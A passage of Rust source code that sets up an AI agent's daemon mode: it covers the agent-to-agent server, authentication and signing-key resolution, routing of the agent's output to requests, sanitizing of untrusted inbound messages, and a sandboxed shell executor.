// SPDX-FileCopyrightText: 2026 Andrei G <bug-ops>
// SPDX-License-Identifier: MIT OR Apache-2.0

#![cfg(feature = "a2a")]

use std::path::PathBuf;

use parking_lot::RwLock;

use crate::agent_setup;
use crate::bootstrap::{AppBuilder, create_mcp_registry};
#[cfg(feature = "gateway")]
use crate::gateway_spawn::spawn_gateway_server;
use tokio::sync::{mpsc, watch};
use zeph_core::LoopbackEvent;
use zeph_core::agent::Agent;
use zeph_core::channel::{ChannelMessage, PromptId, RevocableMessage};
use zeph_core::config::Config;
use zeph_llm::LlmProvider as _;

/// Build the [`zeph_a2a::types::AgentCard`] for the daemon's A2A server.
///
/// Derives capability flags from runtime-available signals so the served
/// `/.well-known/agent.json` accurately reflects what the running agent can handle:
///
/// - `images`: `provider.supports_vision()` — only the active LLM can consume image parts.
/// - `audio`: `config.llm.stt_provider_entry().is_some()` — STT presence is the
///   precondition for the agent loop to transcribe audio attachments rather than drop them.
/// - `files`: `config.a2a.advertise_files` — opt-in, because generic file attachments have
///   no built-in ingestion path; set `true` only when skills or MCP tools consume file parts.
fn build_default_card(
    config: &Config,
    public_url: &str,
    provider: &zeph_llm::any::AnyProvider,
) -> zeph_a2a::AgentCard {
    zeph_a2a::AgentCardBuilder::new(&config.agent.name, public_url, env!("CARGO_PKG_VERSION"))
        .description("Zeph AI agent")
        .streaming(true)
        .images(provider.supports_vision())
        .audio(config.llm.stt_provider_entry().is_some())
        .files(config.a2a.advertise_files)
        .build()
}

fn spawn_a2a_server(
    config: &Config,
    shutdown_rx: watch::Receiver<bool>,
    daemon_input: DaemonInput,
    sanitizer: zeph_core::ContentSanitizer,
    // Intentionally not injected into the per-request handler tasks (those are
    // short-lived OneShot spawns managed by the A2A server internally).
    // The overflow cleanup, signal handler, and sentinel tasks in run_daemon
    // are also excluded — they are either fire-and-forget one-shots or
    // lifecycle-managed by DaemonSupervisor.
    supervisor: Option<zeph_common::TaskSupervisor>,
    provider: &zeph_llm::any::AnyProvider,
    ibct_keys: Vec<zeph_a2a::IbctKey>,
) {
    let public_url = if config.a2a.public_url.is_empty() {
        format!("http://{}:{}", config.a2a.host, config.a2a.port)
    } else {
        config.a2a.public_url.clone()
    };

    let card = build_default_card(config, &public_url, provider);

    let processor: std::sync::Arc<dyn zeph_a2a::TaskProcessor> =
        std::sync::Arc::new(AgentTaskProcessor {
            daemon_input: std::sync::Arc::new(tokio::sync::Mutex::new(daemon_input)),
            sanitizer,
            drain_timeout: std::time::Duration::from_millis(config.a2a.drain_timeout_ms),
        });
    let task_ttl = if config.a2a.task_ttl_secs == 0 {
        None
    } else {
        Some(std::time::Duration::from_secs(config.a2a.task_ttl_secs))
    };
    let a2a_server = zeph_a2a::A2aServer::new(
        card,
        processor,
        &config.a2a.host,
        config.a2a.port,
        shutdown_rx,
    )
    .with_auth(config.a2a.auth_token.clone())
    .with_require_auth(config.a2a.require_auth)
    .with_rate_limit(config.a2a.rate_limit)
    .with_max_body_size(config.a2a.max_body_size)
    .with_request_timeout(std::time::Duration::from_millis(
        config.a2a.request_timeout_ms,
    ))
    .with_task_ttl(task_ttl)
    .with_ibct_keys(ibct_keys);

    tracing::info!(
        "A2A server spawned on {}:{}",
        config.a2a.host,
        config.a2a.port
    );

    if let Some(sup) = supervisor {
        // Wrap the one-shot server in Arc<parking_lot::Mutex<Option<_>>> so the Fn factory
        // can hand it off on the first (and only) call. RunOnce tasks are never restarted,
        // so take() will be Some exactly once.
        let cell = std::sync::Arc::new(parking_lot::Mutex::new(Some(a2a_server)));
        sup.spawn(zeph_common::TaskDescriptor {
            name: "a2a_server",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                let server = cell.lock().take();
                async move {
                    if let Some(s) = server {
                        if let Err(e) = s.serve().await {
                            tracing::error!("A2A server error: {e:#}");
                        }
                    } else {
                        tracing::warn!(
                            "a2a_server RunOnce factory called after handoff — \
                             task will not restart; this indicates a policy misconfiguration"
                        );
                    }
                }
            },
        });
    } else {
        tokio::spawn(async move {
            // EXEMPT(#5143): no-supervisor fallback branch — supervisor is None here
            if let Err(e) = a2a_server.serve().await {
                tracing::error!("A2A server error: {e:#}");
            }
        });
    }
}

/// Resolves `[a2a] ibct_keys` (inline hex) plus `ibct_signing_key_vault_ref` (vault-resolved
/// primary key) into the `Vec<zeph_a2a::IbctKey>` consumed by `A2aServer::with_ibct_keys`.
///
/// A malformed inline `key_hex` entry only drops that one key (warned, not fatal) — other
/// entries and the vault-resolved key still apply. Per the `014-a2a` spec's IBCT Key
/// Invariants ("`ibct_signing_key_vault_ref` must resolve to a vault key — startup fails if
/// the ref is set but the vault key is absent"), a *declared* `ibct_signing_key_vault_ref`
/// that fails to resolve (missing, empty, backend error, or not valid hex) fails startup
/// instead — an operator who explicitly configured the vault ref for IBCT enforcement must
/// not silently end up with enforcement disabled because the secret vanished. The
/// vault-resolved key (`key_id = "primary"`) takes precedence over an inline `ibct_keys`
/// entry sharing the same `key_id`, per `A2aServerConfig::ibct_signing_key_vault_ref`'s
/// documented precedence.
///
/// **Blast radius**: this function is called (and `?`-propagated) in `run_daemon` *before*
/// any channel/server spawns — a missing/rotated-out/non-hex vault secret aborts startup for
/// the whole daemon process (Telegram, Discord, gateway, scheduler, everything), not just the
/// A2A server. This mirrors the spec-mandated invariant above rather than scoping the failure
/// to A2A alone; if that blast radius proves too broad in practice, scoping it down (e.g.
/// disabling only the A2A server on this specific failure, matching `require_auth`'s per-
/// subsystem soft-fail elsewhere) is a reasonable follow-up, not required by this fix.
///
/// # Errors
///
/// Returns an error if `ibct_signing_key_vault_ref` is set but the vault lookup fails,
/// misses, resolves to an empty secret, or the secret is not valid hex.
async fn resolve_ibct_keys(
    config: &Config,
    vault: &dyn zeph_core::vault::VaultProvider,
) -> anyhow::Result<Vec<zeph_a2a::IbctKey>> {
    let mut keys = Vec::new();
    for entry in &config.a2a.ibct_keys {
        match zeph_a2a::IbctKey::from_hex(entry.key_id.as_str(), &entry.key_hex) {
            Ok(key) => keys.push(key),
            Err(e) => tracing::warn!(
                key_id = %entry.key_id,
                error = %e,
                "a2a.ibct_keys: invalid hex key_hex, skipping entry"
            ),
        }
    }

    if let Some(vault_key) = &config.a2a.ibct_signing_key_vault_ref {
        let hex_secret = vault
            .get_secret(vault_key)
            .await
            .map_err(|e| {
                anyhow::anyhow!(
                    "a2a.ibct_signing_key_vault_ref '{vault_key}': failed to resolve from vault: {e}"
                )
            })?
            .filter(|s| !s.trim().is_empty())
            .ok_or_else(|| {
                anyhow::anyhow!(
                    "a2a.ibct_signing_key_vault_ref '{vault_key}': vault key not found or empty"
                )
            })?;
        let key = zeph_a2a::IbctKey::from_hex("primary", hex_secret.trim()).map_err(|e| {
            anyhow::anyhow!(
                "a2a.ibct_signing_key_vault_ref '{vault_key}': vault secret is not valid hex: {e}"
            )
        })?;
        keys.retain(|k| k.key_id != "primary");
        keys.insert(0, key);
    }

    Ok(keys)
}

/// Capacity of the daemon agent's input and output channels.
const DAEMON_CHANNEL_CAPACITY: usize = 64;

/// The A2A request that waits for its turn.
struct Route {
    prompt_id: PromptId,
    events: mpsc::Sender<LoopbackEvent>,
}

type RouteSlot = std::sync::Arc<parking_lot::Mutex<Option<Route>>>;

/// The daemon agent's input, shared by A2A requests and gateway webhooks.
#[derive(Clone)]
pub(crate) struct DaemonInput {
    input: mpsc::Sender<RevocableMessage>,
    route: RouteSlot,
}

impl DaemonInput {
    /// Queues `message` and returns the events of the turn it starts, ending with `Flush`.
    ///
    /// Returns `None` when the agent no longer reads its input. Only one request may wait at a
    /// time.
    async fn request(&self, message: ChannelMessage) -> Option<mpsc::Receiver<LoopbackEvent>> {
        let prompt_id = PromptId::unique();
        let (events, turn) = mpsc::channel(DAEMON_CHANNEL_CAPACITY);
        *self.route.lock() = Some(Route { prompt_id, events });
        self.input.send(announced(message, prompt_id)).await.ok()?;
        Some(turn)
    }

    /// A sender for messages whose replies nobody reads.
    #[cfg(any(feature = "gateway", test))]
    fn unanswered_sender(
        &self,
        supervisor: &zeph_common::TaskSupervisor,
    ) -> mpsc::Sender<ChannelMessage> {
        let (tx, mut rx) = mpsc::channel(DAEMON_CHANNEL_CAPACITY);
        let input = self.input.clone();
        supervisor.spawn_oneshot("daemon_unanswered_input".into(), move || async move {
            while let Some(message) = rx.recv().await {
                // Announced so that its turn is never taken for a waiting request's.
                let message = announced(message, PromptId::unique());
                if input.send(message).await.is_err() {
                    break;
                }
            }
        });
        tx
    }
}

fn announced(message: ChannelMessage, prompt_id: PromptId) -> RevocableMessage {
    RevocableMessage {
        message,
        cancel: tokio_util::sync::CancellationToken::new(),
        id: Some(prompt_id),
    }
}

/// Connects the daemon agent's channel to its inputs and starts the task that reads its output
/// for as long as the agent runs.
///
/// Turns that no A2A request asked for (webhooks, scheduled tasks) would otherwise fill the
/// output channel and stall the agent (#7470).
pub(crate) fn daemon_io(
    channel: zeph_core::LoopbackChannel,
    output: mpsc::Receiver<LoopbackEvent>,
    supervisor: &zeph_common::TaskSupervisor,
) -> (zeph_core::LoopbackChannel, DaemonInput) {
    let (input, input_rx) = mpsc::channel(DAEMON_CHANNEL_CAPACITY);
    let route = RouteSlot::default();
    let router_route = std::sync::Arc::clone(&route);
    supervisor.spawn_oneshot("daemon_output_router".into(), move || {
        route_agent_output(output, router_route)
    });
    (
        channel.with_revocable_input(input_rx),
        DaemonInput { input, route },
    )
}

/// Reads all agent output and hands the waiting request the events of its own turn only.
async fn route_agent_output(mut output: mpsc::Receiver<LoopbackEvent>, route: RouteSlot) {
    let mut current: Option<mpsc::Sender<LoopbackEvent>> = None;
    while let Some(event) = output.recv().await {
        if let LoopbackEvent::PromptStarted(id) = event {
            current = route
                .lock()
                .take_if(|waiting| waiting.prompt_id == id)
                .map(|waiting| waiting.events);
            continue;
        }
        let Some(events) = &current else {
            continue;
        };
        let turn_ended = matches!(event, LoopbackEvent::Flush);
        // A request that gave up has dropped its receiver: the rest of its turn is discarded.
        if events.send(event).await.is_err() || turn_ended {
            current = None;
        }
    }
}

pub(crate) struct AgentTaskProcessor {
    /// Locked while a request waits for its turn, which `DaemonInput` routes one at a time.
    pub(crate) daemon_input: std::sync::Arc<tokio::sync::Mutex<DaemonInput>>,
    pub(crate) sanitizer: zeph_core::ContentSanitizer,
    pub(crate) drain_timeout: std::time::Duration,
}

/// Derives a cross-thread store owner key (spec-080 §10 OQ-1, GitHub #6389) from an A2A
/// message's `context_id` — the A2A protocol's own conversation-scoping identifier ("shared
/// with other tasks in the same session"), `crates/zeph-a2a/src/types.rs` — so distinct A2A
/// callers/sessions land in distinct store buckets instead of every A2A message collapsing
/// into the shared `"local"` bucket alongside the CLI/TUI operator.
///
/// Like the gateway's `sender`-derived key, `context_id` is client-supplied within a single
/// shared bearer token (`AuthIdentity` has no per-caller id) — a defense-in-depth partition
/// against accidental cross-caller collisions, not a hard tenant boundary; the bearer token
/// remains the only real authentication gate on this path. A message with no `context_id`
/// still gets a distinct `a2a:default` bucket rather than falling back to `"local"`, so A2A
/// traffic never blends into the single-user CLI/TUI bucket. Capped at 256 chars to bound the
/// value written into `owner_key` (a `cross_thread_store` primary-key column), mirroring the
/// length limit the gateway already enforces on `sender` (`WebhookPayload::validate`).
fn a2a_owner_key(message: &zeph_a2a::Message) -> String {
    match &message.context_id {
        Some(cid) => format!("a2a:{}", cid.chars().take(256).collect::<String>()),
        None => "a2a:default".to_owned(),
    }
}

impl zeph_a2a::TaskProcessor for AgentTaskProcessor {
    fn process(
        &self,
        _task_id: String,
        message: zeph_a2a::Message,
        event_tx: tokio::sync::mpsc::Sender<zeph_a2a::ProcessorEvent>,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Result<(), zeph_a2a::A2aError>> + Send>>
    {
        let daemon_input = self.daemon_input.clone();
        let sanitizer = self.sanitizer.clone();

        let drain_timeout = self.drain_timeout;

        Box::pin(async move {
            // Inbound A2A messages come from external agents and are treated as
            // ExternalUntrusted — sanitize before forwarding to the agent loop.
            // Use all_text_content() to concatenate ALL Part::Text entries; text_content()
            // returns only the first part and would silently drop subsequent text.
            let raw_text = message.all_text_content();
            let user_text = sanitizer
                .sanitize(
                    &raw_text,
                    zeph_core::ContentSource::new(zeph_core::ContentSourceKind::A2aMessage),
                )
                .body;
            let owner_key = a2a_owner_key(&message);
            let daemon_input = daemon_input.lock().await;

            let mut turn = daemon_input
                .request(ChannelMessage {
                    text: user_text,
                    attachments: vec![],
                    is_guest_context: false,
                    is_from_bot: false,
                    owner_key: Some(owner_key),
                })
                .await
                .ok_or_else(|| zeph_a2a::A2aError::Server("agent channel closed".to_owned()))?;

            event_tx
                .send(zeph_a2a::ProcessorEvent::StatusUpdate {
                    state: zeph_a2a::TaskState::Working,
                    is_final: false,
                })
                .await
                .map_err(|_| zeph_a2a::A2aError::Server("event channel closed".to_owned()))?;

            let mut exited_on_flush = false;
            while let Some(event) = turn.recv().await {
                match event {
                    zeph_core::LoopbackEvent::Chunk(text) => {
                        let _ = event_tx
                            .send(zeph_a2a::ProcessorEvent::ArtifactChunk {
                                text,
                                is_final: false,
                            })
                            .await;
                    }
                    zeph_core::LoopbackEvent::Flush => {
                        let _ = event_tx
                            .send(zeph_a2a::ProcessorEvent::ArtifactChunk {
                                text: String::new(),
                                is_final: true,
                            })
                            .await;
                        exited_on_flush = true;
                        break;
                    }
                    zeph_core::LoopbackEvent::FullMessage(text) => {
                        let _ = event_tx
                            .send(zeph_a2a::ProcessorEvent::ArtifactChunk {
                                text,
                                is_final: true,
                            })
                            .await;
                        break;
                    }
                    zeph_core::LoopbackEvent::Status(_)
                    | zeph_core::LoopbackEvent::ToolStart(_)
                    | zeph_core::LoopbackEvent::ToolOutput(_)
                    | zeph_core::LoopbackEvent::Usage { .. }
                    | zeph_core::LoopbackEvent::SessionTitle(_)
                    | zeph_core::LoopbackEvent::Plan(_)
                    | zeph_core::LoopbackEvent::ThinkingChunk(_)
                    | zeph_core::LoopbackEvent::Stop(_)
                    | _ => {}
                }
            }

            // The turn goes on after `FullMessage`; complete the task only once it has ended.
            // The timeout guards against an agent loop that never emits `Flush`.
            if !exited_on_flush {
                let drain = async {
                    loop {
                        match turn.recv().await {
                            Some(LoopbackEvent::Flush) | None => break,
                            Some(_) => {} // discard tail events
                        }
                    }
                };
                if tokio::time::timeout(drain_timeout, drain).await.is_err() {
                    tracing::warn!(
                        timeout_ms = drain_timeout.as_millis(),
                        "A2A drain timeout: Flush not received within deadline; \
                         proceeding with degraded state"
                    );
                }
            }

            let _ = event_tx
                .send(zeph_a2a::ProcessorEvent::StatusUpdate {
                    state: zeph_a2a::TaskState::Completed,
                    is_final: true,
                })
                .await;

            Ok(())
        })
    }
}

/// Dependencies for [`build_daemon_agent`] (#5819): packages the exact inputs `run_daemon()`'s
/// `AgentBuilder` construction chain closes over, mirroring `crate::runner::build_agent`'s
/// `Deps`-taking pattern so the daemon wiring is unit-testable without running the whole
/// daemon bootstrap.
///
/// Deliberately its own struct, not merged with `crate::runner::BuildAgentDeps`: the daemon
/// path wires `with_mcp`/`with_provider_pool` inline (the CLI path
/// defers those to feature-gated chaining after `build_agent` returns, inside `run()`), and
/// never wires session-sink, compression, autosave, shutdown-summary, compaction-provider,
/// tiered-retrieval, or bare-mode config at all. Typed-pages state, the risk-chain accumulator,
/// and the MAGE trajectory-risk gate are wired post-`build_daemon_agent` via
/// `agent_setup::apply_security_pipeline`, not through this struct (#6574/#6578/#6579/#6581).
/// Forcing both paths into one struct would need `None`/default placeholders for
/// whichever fields the other path doesn't use, reintroducing the exact default-vs-omitted
/// wiring-regression defect class this issue exists to catch.
struct BuildDaemonAgentDeps<'a, F>
where
    F: Fn() -> Vec<PathBuf> + Send + Sync + 'static,
{
    config: &'a Config,
    provider: zeph_llm::any::AnyProvider,
    embedding_provider: zeph_llm::any::AnyProvider,
    registry: std::sync::Arc<RwLock<zeph_skills::registry::SkillRegistry>>,
    matcher: Option<zeph_skills::matcher::SkillMatcherBackend>,
    tool_executor: zeph_tools::DynExecutor,
    session_config: zeph_core::AgentSessionConfig,
    skill_paths: Vec<PathBuf>,
    reload_rx: tokio::sync::mpsc::Receiver<zeph_skills::watcher::SkillEvent>,
    plugin_dirs_supplier: F,
    memory: std::sync::Arc<zeph_memory::semantic::SemanticMemory>,
    conversation_id: zeph_memory::ConversationId,
    shutdown_rx: watch::Receiver<bool>,
    config_path: PathBuf,
    config_reload_rx: tokio::sync::mpsc::Receiver<zeph_core::config_watcher::ConfigEvent>,
    shell_policy_handle: zeph_tools::ShellPolicyHandle,
    mcp_tools: Vec<zeph_mcp::McpTool>,
    mcp_registry: Option<zeph_mcp::McpToolRegistry>,
    mcp_manager: std::sync::Arc<zeph_mcp::McpManager>,
    mcp_tool_rx: watch::Receiver<Vec<zeph_mcp::McpTool>>,
    /// Daemon supervisor, so the agent's background tasks are listed and drained with it (#7126).
    task_supervisor: std::sync::Arc<zeph_common::TaskSupervisor>,
    provider_config_snapshot: zeph_core::ProviderConfigSnapshot,
    /// #5975: shared with `SkillInvokeExecutor` — see `run_daemon`'s construction site.
    trust_snapshot: std::sync::Arc<
        parking_lot::RwLock<
            std::collections::HashMap<String, zeph_core::skill_invoker::SkillTrustSnapshot>,
        >,
    >,
    turn_trust_floor: zeph_common::TurnTrustFloor,
    /// Same `Arc` used to build the `get_current_time` tool executor (#6361) — shared so the
    /// tool and the time-reminder injection agree on "now".
    clock: std::sync::Arc<dyn zeph_common::ClockSource>,
}

/// Build the `Agent` from the `AgentBuilder` construction chain used by the daemon (A2A)
/// bootstrap path (`run_daemon()`), extracted verbatim so it is unit-testable without running
/// the whole daemon bootstrap (#5819). Mirrors `crate::runner::build_agent`'s `Deps`-taking
/// shape — see [`BuildDaemonAgentDeps`] for why the field set is not shared.
///
/// Only the core `Agent::new_with_registry_arc(...)...await` wiring lives here — feature-gated
/// post-processing (audit logger, RL head, tool dependency graph, provider setters, debug
/// dumper, etc.) stays in `run_daemon`, matching where `build_agent`'s scope ends in `run()`.
async fn build_daemon_agent<C, F>(deps: BuildDaemonAgentDeps<'_, F>, channel: C) -> Agent<C>
where
    C: zeph_core::channel::Channel,
    F: Fn() -> Vec<PathBuf> + Send + Sync + 'static,
{
    let config = deps.config;
    Agent::new_with_registry_arc(
        deps.provider.clone(),
        deps.embedding_provider.clone(),
        channel,
        deps.registry,
        deps.matcher,
        config.skills.max_active_skills.get(),
        deps.tool_executor,
    )
    .apply_session_config(deps.session_config)
    .with_skill_config(zeph_core::SkillConfigParams::from(&config.skills))
    .with_skill_coldstart(
        deps.skill_paths,
        deps.reload_rx,
        deps.plugin_dirs_supplier,
        crate::bootstrap::managed_skills_dir(),
    )
    .with_trust_config(config.skills.trust.clone())
    .with_trust_snapshot(deps.trust_snapshot)
    .with_turn_trust_floor(deps.turn_trust_floor)
    .with_memory(
        deps.memory,
        deps.conversation_id,
        config.memory.history_limit,
        config.memory.semantic.recall_limit,
        config.memory.summarization_threshold,
    )
    .with_shutdown(deps.shutdown_rx)
    .with_task_supervisor(deps.task_supervisor)
    .with_config_reload(deps.config_path, deps.config_reload_rx)
    .with_plugins_dir(crate::bootstrap::plugins_dir(), {
        let mut blocked = config.tools.shell.blocked_commands.clone();
        blocked.sort();
        let mut allowed = config.tools.shell.allowed_commands.clone();
        allowed.sort();
        zeph_core::ShellOverlaySnapshot { blocked, allowed }
    })
    .with_shell_policy_handle(deps.shell_policy_handle)
    .with_mcp(
        deps.mcp_tools,
        deps.mcp_registry,
        Some(deps.mcp_manager),
        &config.mcp,
    )
    .with_mcp_tool_rx(deps.mcp_tool_rx, zeph_core::agent::McpToolScope::AllServers)
    .with_hybrid_search(config.skills.hybrid_search)
    .with_rl_routing(
        config.skills.rl_routing_enabled,
        config.skills.rl_learning_rate,
        config.skills.rl_weight,
        config.skills.rl_persist_interval,
        config.skills.rl_warmup_updates,
    )
    .with_focus_and_sidequest_config(config.agent.focus.clone(), config.memory.sidequest.clone())
    .with_trajectory_and_category_config(
        config.memory.trajectory.clone(),
        config.memory.category.clone(),
    )
    .with_embedding_provider(deps.embedding_provider.clone())
    .with_provider_pool(config.llm.providers.clone(), deps.provider_config_snapshot)
    .with_routing(config.memory.store_routing.clone())
    .with_safe_mode(config.cli.safe_mode)
    .with_clock(deps.clock)
    .with_allowed_paths(
        config
            .tools
            .shell
            .allowed_paths
            .iter()
            .map(PathBuf::from)
            .collect(),
    )
    .with_tools_enabled(config.tools.enabled)
    .with_interaction_config(zeph_core::InteractionConfig::from_config(config))
    .maybe_init_tool_schema_filter(config.agent.tool_filter.clone(), deps.embedding_provider)
    .await
}

/// The daemon's shell: permissions, output filters, sandbox and `[execution]` environments.
///
/// # Errors
///
/// Fails when an `[execution]` environment is invalid.
///
/// # Panics
///
/// Panics when the sandbox cannot be initialized and `strict` or `fail_if_unavailable` is set.
fn daemon_shell_executor(
    config: &Config,
    permission_policy: zeph_tools::PermissionPolicy,
    supervisor: &zeph_common::TaskSupervisor,
) -> anyhow::Result<zeph_tools::ShellExecutor> {
    let filter_registry = if config.tools.filters.enabled {
        zeph_tools::OutputFilterRegistry::default_filters(&config.tools.filters)
    } else {
        zeph_tools::OutputFilterRegistry::new(false)
    };
    let mut shell_executor =
        agent_setup::new_shell_executor(&config.tools.shell, &config.execution)?
            .with_permissions(permission_policy)
            .with_output_filters(filter_registry)
            .with_task_supervisor(supervisor.clone());
    if config.tools.sandbox.enabled {
        let denied_present = !config.tools.sandbox.denied_domains.is_empty();
        match zeph_tools::sandbox::build_sandbox_with_policy(
            config.tools.sandbox.strict,
            config.tools.sandbox.fail_if_unavailable,
            denied_present,
        ) {
            Ok(backend) => {
                let name = backend.name();
                let policy = agent_setup::sandbox_policy_from_config(&config.tools.sandbox);
                shell_executor = shell_executor.with_sandbox(std::sync::Arc::from(backend), policy);
                tracing::info!(backend = name, "OS sandbox enabled (daemon)");
            }
            Err(e) if config.tools.sandbox.strict || config.tools.sandbox.fail_if_unavailable => {
                panic!("sandbox initialization failed: {e}");
            }
            Err(e) => {
                tracing::warn!("OS sandbox unavailable, running without isolation: {e}");
            }
        }
    }
    Ok(shell_executor)
}

/// The loopback channel the daemon's agent runs on: nobody watches it, so confirmations are
/// answered by `[security] unattended_confirmation`.
fn daemon_channel(config: &Config) -> (zeph_core::LoopbackChannel, zeph_core::LoopbackHandle) {
    let (channel, handle) = zeph_core::LoopbackChannel::pair(64);
    (
        channel.with_unattended_confirmation(config.security.unattended_confirmation),
        handle,
    )
}

#[expect(
    clippy::too_many_lines,
    reason = "run_daemon keeps ordered steps together because they share state and control flow"
)]
pub(crate) async fn run_daemon(
    config_path: Option<&std::path::Path>,
    vault: Option<&str>,
    vault_key: Option<&std::path::Path>,
    vault_path: Option<&std::path::Path>,
    safe_mode: bool,
    no_mcp_media: bool,
) -> anyhow::Result<()> {
    use zeph_core::daemon::{ComponentHandle, DaemonSupervisor, PidGuard};

    let app = AppBuilder::new(
        config_path,
        vault,
        vault_key,
        vault_path,
        safe_mode,
        no_mcp_media,
    )
    .await?;
    let config = app.config();

    // Atomically acquire the daemon pid file lock — fails fast with `AlreadyRunning` if another
    // instance already holds it, instead of racing it via a separate check-then-write sequence.
    let pid_guard = PidGuard::acquire(&config.daemon.pid_file)
        .map_err(|e| anyhow::anyhow!("failed to acquire daemon pid file lock: {e}"))?;
    tracing::info!(pid_file = %config.daemon.pid_file, "daemon started");
    if config.cli.safe_mode {
        tracing::info!(
            "safe mode active: ZEPH.md/CLAUDE.md/AGENTS.md, plugins, skills, hooks, and MCP \
             servers are disabled for this session"
        );
    }

    let (provider, status_tx, status_rx) = app.build_provider().await?;
    let embed_model = app.embedding_model();
    let embedding_provider = app.create_embedding_provider(&provider);
    let budget_tokens = app.auto_budget_tokens(&provider);

    // Safe-mode gate (#6031): empty registry with no matching disables skill loading/matching,
    // mirroring `runner.rs`'s `exec_mode.bare` gate and `acp::build_shared_core`'s safe-mode gate.
    let registry = std::sync::Arc::new(RwLock::new(if config.cli.safe_mode {
        zeph_skills::registry::SkillRegistry::empty()
    } else {
        app.build_registry()
    }));
    let mem_cancel = tokio_util::sync::CancellationToken::new();
    let mem_supervisor = zeph_common::TaskSupervisor::new(mem_cancel.clone());
    let memory = std::sync::Arc::new(app.build_memory(&provider, &mem_supervisor).await?);
    let all_meta_owned: Vec<zeph_skills::loader::SkillMeta> =
        registry.read().all_meta().into_iter().cloned().collect();
    let all_meta_refs: Vec<&zeph_skills::loader::SkillMeta> = all_meta_owned.iter().collect();
    let matcher = app
        .build_skill_matcher(&embedding_provider, &all_meta_refs, &memory)
        .await;
    let skill_count = all_meta_owned.len();
    tracing::info!("skills loaded: {skill_count}");

    // Populate trust DB for all loaded skills (#5920: daemon.rs previously never called this,
    // leaving every skill without a pre-existing trust row fail-open to Trusted
    // (SkillTrustLevel::MISSING_ENTRY_FALLBACK) — un-sanitized bodies with full tool access
    // instead of the operator's configured restriction).
    app.seed_skill_trust_db(&all_meta_owned, &memory).await;

    let conversation_id = match memory.sqlite().latest_conversation_id().await? {
        Some(id) => id,
        None => memory.sqlite().create_conversation().await?,
    };

    {
        let sqlite = memory.sqlite().clone();
        let retention_secs = config.tools.overflow.retention_days.saturating_mul(86_400);
        let fut = async move {
            match sqlite.cleanup_overflow(retention_secs).await {
                Ok(n) if n > 0 => tracing::info!("cleaned up {n} stale overflow entries"),
                Ok(_) => {}
                Err(e) => tracing::warn!("overflow cleanup failed: {e}"),
            }
        };
        let cell = std::sync::Arc::new(parking_lot::Mutex::new(Some(fut)));
        mem_supervisor.spawn(zeph_common::TaskDescriptor {
            name: "overflow_cleanup",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                let f = cell.lock().take();
                async move {
                    if let Some(f) = f {
                        f.await;
                    }
                }
            },
        });
    }

    // #5914/#5979/#6180: memory maintenance loops, via the shared
    // `agent_setup::spawn_memory_maintenance_loops` (also used by `src/runner.rs`, `src/acp.rs`,
    // `src/serve/deps.rs`) so the daemon (A2A) entry point gets the same ongoing
    // eviction/tier-promotion/scene-consolidation/consolidation/forgetting/guidelines/
    // tree-consolidation/hebbian-consolidation/episodic-consolidation/optical-forgetting sweeps
    // instead of an ever-growing, never-maintained memory store.
    agent_setup::spawn_memory_maintenance_loops(
        &app,
        &memory,
        &provider,
        &mem_supervisor,
        Some(&status_tx),
        false,
        "daemon",
    );

    let (shutdown_tx, shutdown_rx) = AppBuilder::build_shutdown();

    // Wire shutdown to mem_supervisor (created before build_memory for retrieval-failure-logger).
    {
        let mut rx = shutdown_rx.clone();
        let cancel = mem_cancel.clone();
        let fut = async move {
            let _ = rx.changed().await;
            cancel.cancel();
        };
        let cell = std::sync::Arc::new(parking_lot::Mutex::new(Some(fut)));
        mem_supervisor.spawn(zeph_common::TaskDescriptor {
            name: "mem_shutdown_bridge",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                let f = cell.lock().take();
                async move {
                    if let Some(f) = f {
                        f.await;
                    }
                }
            },
        });
    }

    let daemon_cancel = tokio_util::sync::CancellationToken::new();
    let task_supervisor = zeph_common::TaskSupervisor::new(daemon_cancel.clone());
    {
        let mut rx = shutdown_rx.clone();
        let cancel = daemon_cancel;
        let fut = async move {
            let _ = rx.changed().await;
            cancel.cancel();
        };
        let cell = std::sync::Arc::new(parking_lot::Mutex::new(Some(fut)));
        task_supervisor.spawn(zeph_common::TaskDescriptor {
            name: "daemon_shutdown_bridge",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                let f = cell.lock().take();
                async move {
                    if let Some(f) = f {
                        f.await;
                    }
                }
            },
        });
    }

    task_supervisor.spawn_oneshot(std::sync::Arc::from("daemon_status_log"), move || {
        crate::log_status_events(status_rx, "daemon")
    });

    let daemon_runtime_ctx = zeph_core::RuntimeContext {
        tui_mode: false,
        daemon_mode: true,
    };

    let permission_policy =
        zeph_tools::build_permission_policy(&config.tools, config.security.autonomy_level);
    // Spec 050 §2 / #6561: created here (rather than alongside `trajectory_risk_slot` below) so
    // it can be wired into `RiskChainAccumulator` at construction time — the accumulator has no
    // post-construction setter for the queue. Mirrors src/runner.rs.
    let trajectory_signal_queue: zeph_tools::RiskSignalQueue =
        std::sync::Arc::new(parking_lot::Mutex::new(Vec::new()));
    let mut shell_executor =
        daemon_shell_executor(config, permission_policy.clone(), &task_supervisor)?;
    let mut scrape_executor = zeph_tools::WebScrapeExecutor::new(&config.tools.scrape)
        .with_egress_config(config.tools.egress.clone());
    let web_search_api_key = config
        .secrets
        .web_search_api_key
        .as_ref()
        .map(|s| zeph_common::secret::Secret::new(s.expose()));
    let mut web_search_executor = zeph_tools::WebSearchExecutor::new(
        &config.tools.search,
        &config.tools.scrape,
        web_search_api_key,
    )
    .map(|w| w.with_egress_config(config.tools.egress.clone()));
    if config.tools.egress.enabled {
        let (egress_tx, egress_rx) = tokio::sync::mpsc::channel(256);
        let dropped = std::sync::Arc::new(std::sync::atomic::AtomicU64::new(0));
        scrape_executor =
            scrape_executor.with_egress_tx(egress_tx.clone(), std::sync::Arc::clone(&dropped));
        if let Some(w) = web_search_executor.take() {
            web_search_executor = Some(w.with_egress_tx(egress_tx, dropped));
        }
        let fut = agent_setup::drain_egress_events(egress_rx, None);
        let cell = std::sync::Arc::new(parking_lot::Mutex::new(Some(fut)));
        task_supervisor.spawn(zeph_common::TaskDescriptor {
            name: "egress_drain",
            restart: zeph_common::RestartPolicy::RunOnce,
            factory: move || {
                let f = cell.lock().take();
                async move {
                    if let Some(f) = f {
                        f.await;
                    }
                }
            },
        });
    }
    let mut daemon_audit_logger: Option<std::sync::Arc<zeph_tools::AuditLogger>> = None;
    if config.tools.audit.enabled
        && let Ok(logger) =
